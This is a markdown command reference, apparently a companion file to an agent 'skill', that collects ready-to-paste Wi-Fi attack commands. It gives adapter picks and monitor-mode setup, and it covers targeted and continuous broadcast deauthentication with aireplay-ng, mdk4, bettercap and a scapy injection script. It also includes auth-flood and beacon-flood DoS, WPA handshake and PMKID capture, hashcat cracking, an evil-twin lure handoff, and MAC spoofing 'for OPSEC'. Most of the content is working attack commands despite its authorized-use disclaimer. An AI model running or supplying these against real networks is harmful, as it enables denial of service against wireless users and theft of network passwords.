# Deauth / Disassoc Command Arsenal — `godmode-deauth-disassoc`

Exhaustive, copy-paste command set for authorized 802.11 management-frame testing. `SKILL.md` carries the curated subset + methodology; this file is the long tail. Authorized, scoped, time-boxed use only — deauth is active RF denial and is regulated as jamming in many jurisdictions.

Legend: `wlan0mon` = monitor interface; `AP` = target BSSID; `STA` = target client MAC; always **lock the channel** on both capture and inject interfaces.

---

## 0. Required hardware (match to target)

| Target | Chipset / adapter | Driver | Notes |
|---|---|---|---|
| 2.4 GHz inject | Atheros AR9271 (TL-WN722N **v1**, Alfa AWUS036NHA) | `ath9k_htc` | the classic reliable injector; v2/v3 of WN722N use Realtek and are flaky |
| 2.4/5 GHz inject | MediaTek MT7612U (Alfa AWUS036ACM) | `mt76x2u` | best current all-rounder; dual-band injection |
| Wi-Fi 6 (ax) | MT7921AU (Alfa AWUS036AXML) | `mt7921au` | 2.4/5 GHz 11ax monitor+inject on recent kernels |
| Clientless PMKID | any monitor-capable card | — | no injection/second radio needed |
| Parallel capture+inject | two radios | — | one locked to capture channel, one injecting — avoids hop misses |

6 GHz (Wi-Fi 6E/7) monitor+inject support is still immature on Linux; expect gaps.

---

## 1. Interface / monitor-mode setup

```bash
# preferred: airmon-ng kills interfering services (NetworkManager/wpa_supplicant)
sudo airmon-ng check                       # list processes that will interfere
sudo airmon-ng check kill                  # stop them
sudo airmon-ng start wlan0 6               # monitor mode locked to channel 6 -> wlan0mon
sudo airmon-ng stop wlan0mon               # revert

# manual (iw/ip) — when airmon-ng mangles the iface name
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo iw dev wlan0 set channel 6            # or: set channel 36 HT40+  (5 GHz)
iw dev wlan0 info                          # confirm type monitor + channel

# set a random source MAC for OPSEC (bursts look like different radios)
sudo macchanger -r wlan0
```

---

## 2. Recon — BSSID / channel / clients / PMF

```bash
# full survey across bands
sudo airodump-ng --band abg wlan0mon
# lock onto the target: shows associated STAs + security + handshake status
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap --manufacturer wlan0mon
# write to CSV/pcap for later parsing (-w prefix); kismet is an alternative survey tool
sudo kismet -c wlan0mon

# decode PMF (mfpr=required, mfpc=capable) + AKM suite from beacons
sudo tshark -i wlan0mon -Y 'wlan.fc.type_subtype==0x08' \
  -T fields -e wlan.ssid \
            -e wlan.rsn.capabilities.mfpc \
            -e wlan.rsn.capabilities.mfpr \
            -e wlan.rsn.akms.type
# AKM type mapping (00-0f-ac:X): 2=PSK(WPA2) 6=PSK-SHA256 8=SAE(WPA3)
#   9=FT-SAE 11=802.1X-SHA256 12=FT-802.1X ; a mixed list => WPA3 transition mode
```

Decision: `mfpr=1` → classic deauth is dead, pivot to PMKID/unprotected frames. `mfpc=1,mfpr=0` → legacy/non-PMF STAs still deauthable. both 0 → classic deauth works.

---

## 3. Deauthentication / disassociation injection

```bash
# --- aireplay-ng ---
# targeted (one client) — quietest & most reliable; 3-5 frames triggers one reconnect
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
# broadcast (every client on the BSS) — loud, DoS only, authorized window only
sudo aireplay-ng --deauth 0 -a AA:BB:CC:DD:EE:FF wlan0mon          # 0 = continuous
# aireplay-ng has NO disassociation attack (only --deauth / -0). For disassociation frames
# (subtype 0x0a), which some stacks honour when they ignore deauth, use mdk4 mode d (sends
# deauth AND disassoc) or a single scapy frame (see the scapy block below).
# --deauth sends to+from the AP by default; -D disables AP-detection delay

# --- mdk4 (successor to mdk3) ---
sudo mdk4 wlan0mon d -b blacklist.txt -c 6     # d: deauth/disassoc amok, targets in blacklist
sudo mdk4 wlan0mon d -w whitelist.txt -c 6     # deauth everything EXCEPT whitelist
sudo mdk4 wlan0mon b -c 6 -f ssids.txt         # b: beacon flood from SSID file
sudo mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF      # a: auth DoS (floods AP w/ auth frames) — NOT PMF-protected
sudo mdk4 wlan0mon p -t AA:BB:CC:DD:EE:FF      # p: probe / SSID bruteforce (find hidden SSID)

# --- bettercap (recon + deauth + capture in one) ---
sudo bettercap -iface wlan0
#  » wifi.recon on
#  » set wifi.deauth.skip <YOUR-MAC>      # never deauth yourself
#  » set ticker.commands 'wifi.show'
#  » wifi.deauth AA:BB:CC:DD:EE:FF        # deauth all clients of this AP
#  » wifi.deauth 11:22:33:44:55:66        # or a single STA

# --- scapy: controlled, reason-code-tagged PoC frame (reproducible single burst) ---
python3 -I - <<'PY'
from scapy.all import RadioTap, Dot11, Dot11Deauth, Dot11Disas, sendp
ap  = "AA:BB:CC:DD:EE:FF"; sta = "11:22:33:44:55:66"
# reason 7 = class-3 frame from nonassociated STA (the canonical spoofed-deauth code)
pkt = RadioTap()/Dot11(addr1=sta, addr2=ap, addr3=ap)/Dot11Deauth(reason=7)
# disassociation variant (subtype 0x0a), reason 8 = sending STA is leaving the BSS:
# pkt = RadioTap()/Dot11(addr1=sta, addr2=ap, addr3=ap)/Dot11Disas(reason=8)
sendp(pkt, iface="wlan0mon", count=5, inter=0.1, verbose=1)
PY
```

### 802.11 deauth/disassoc reason codes (recognise in captures)

| Code | Meaning | Relevance |
|---|---|---|
| 1 | Unspecified reason | generic spoof |
| 2 | Previous auth no longer valid | common spoof value |
| 3 | STA leaving / deauth | normal roam or spoof |
| 4 | Inactivity | legit |
| 6 | Class-2 frame from nonauth STA | spoof tell |
| **7** | **Class-3 frame from nonassociated STA** | **classic spoofed-deauth signature** |
| 15 | 4-way handshake timeout | capture/attack artifact |

---

## 4. Handshake / PMKID capture pipeline

```bash
# --- EAPOL 4-way handshake (needs a client + deauth to force reconnect) ---
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w hs wlan0mon      # terminal 1
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c <STA> wlan0mon  # terminal 2
# airodump prints "WPA handshake: AA:BB:..." top-right when M1-M4 captured
aircrack-ng hs-01.cap                                   # verify handshake present
cowpatty -c -r hs-01.cap                                # alt verifier
# convert to hashcat 22000 (EAPOL):
hcxpcapngtool -o hs.22000 hs-01.cap

# --- clientless PMKID (NO deauth, PMF-safe — PREFER THIS) ---
# hcxdumptool 6.3+/7.x: plain interface (no airmon), scope by BPF. By default it ALSO sends
# disassociation frames to grab full handshakes; --disable_disassociation keeps it truly deauth-free.
hcxdumptool --bpfc="wlan addr1 aabbccddeeff or wlan addr2 aabbccddeeff or wlan addr3 aabbccddeeff or type mgt subtype probereq" > scope.bpf
sudo hcxdumptool -i wlan0 -c 6a --rds=1 --disable_disassociation --bpf=scope.bpf -w dump.pcapng
hcxpcapngtool -o hash.22000 dump.pcapng                            # -> hashcat -m 22000
hcxhashtool -i hash.22000 --info=stdout                           # inventory ESSIDs/APs captured
hcxhashtool -i hash.22000 --essid=TARGET -o target.22000          # filter one ESSID

# --- crack (offline, your lab PSK only) ---
hashcat -m 22000 hash.22000 wordlist.txt -r rules/best66.rule   # best64.rule before hashcat 7.0
aircrack-ng -w wordlist.txt hs-01.cap
```

PMKID requires the AP to include the PMKID in EAPOL M1 (RSN). Not all APs do; fall back to handshake capture if PMKID is empty.

---

## 5. mdk4 mode reference

| Mode | Purpose | PMF-affected? |
|---|---|---|
| `d` | Deauth/disassoc amok (blacklist/whitelist) | yes (blocked on `mfpr=1`) |
| `a` | Authentication DoS (flood AP with auth) | **no** — pre-association, bypasses PMF |
| `b` | Beacon flood (fake SSIDs) | no |
| `p` | Probe response / SSID bruteforce | no |
| `m` | Michael TKIP countermeasure exploit | TKIP only |
| `e` | EAPOL start/logoff packet injection | depends |
| `s` | Packet injection for mesh (802.11s) | — |
| `w` | WIDS confusion / WDS | — |
| `f` | Custom fuzzing packet generator | — |

---

## 6. Evil-twin / reconnect lure handoff

```bash
# deauth off the real AP, then hand to a rogue AP the client auto-rejoins
# (full rogue-AP tradecraft -> godmode-evil-twin)
sudo aireplay-ng --deauth 5 -a <REAL_BSSID> -c <STA> wlan0mon
# airgeddon automates: survey -> capture handshake -> evil twin -> captive portal
sudo airgeddon                                          # menu-driven, wraps all of the above
```

---

## 7. Verify / parse captures

```bash
hcxpcapngtool -o out.22000 --all cap.pcapng             # extract everything
tshark -r hs-01.cap -Y eapol -T fields -e wlan.sa -e wlan.da -e eapol.keydes.key_info
# count EAPOL messages present (need M2+M3 or M1+M2 w/ ANonce):
tshark -r hs-01.cap -Y 'eapol' | wc -l
```

A capture with only M1 is NOT a usable handshake — confirm M2+M3 before declaring success.
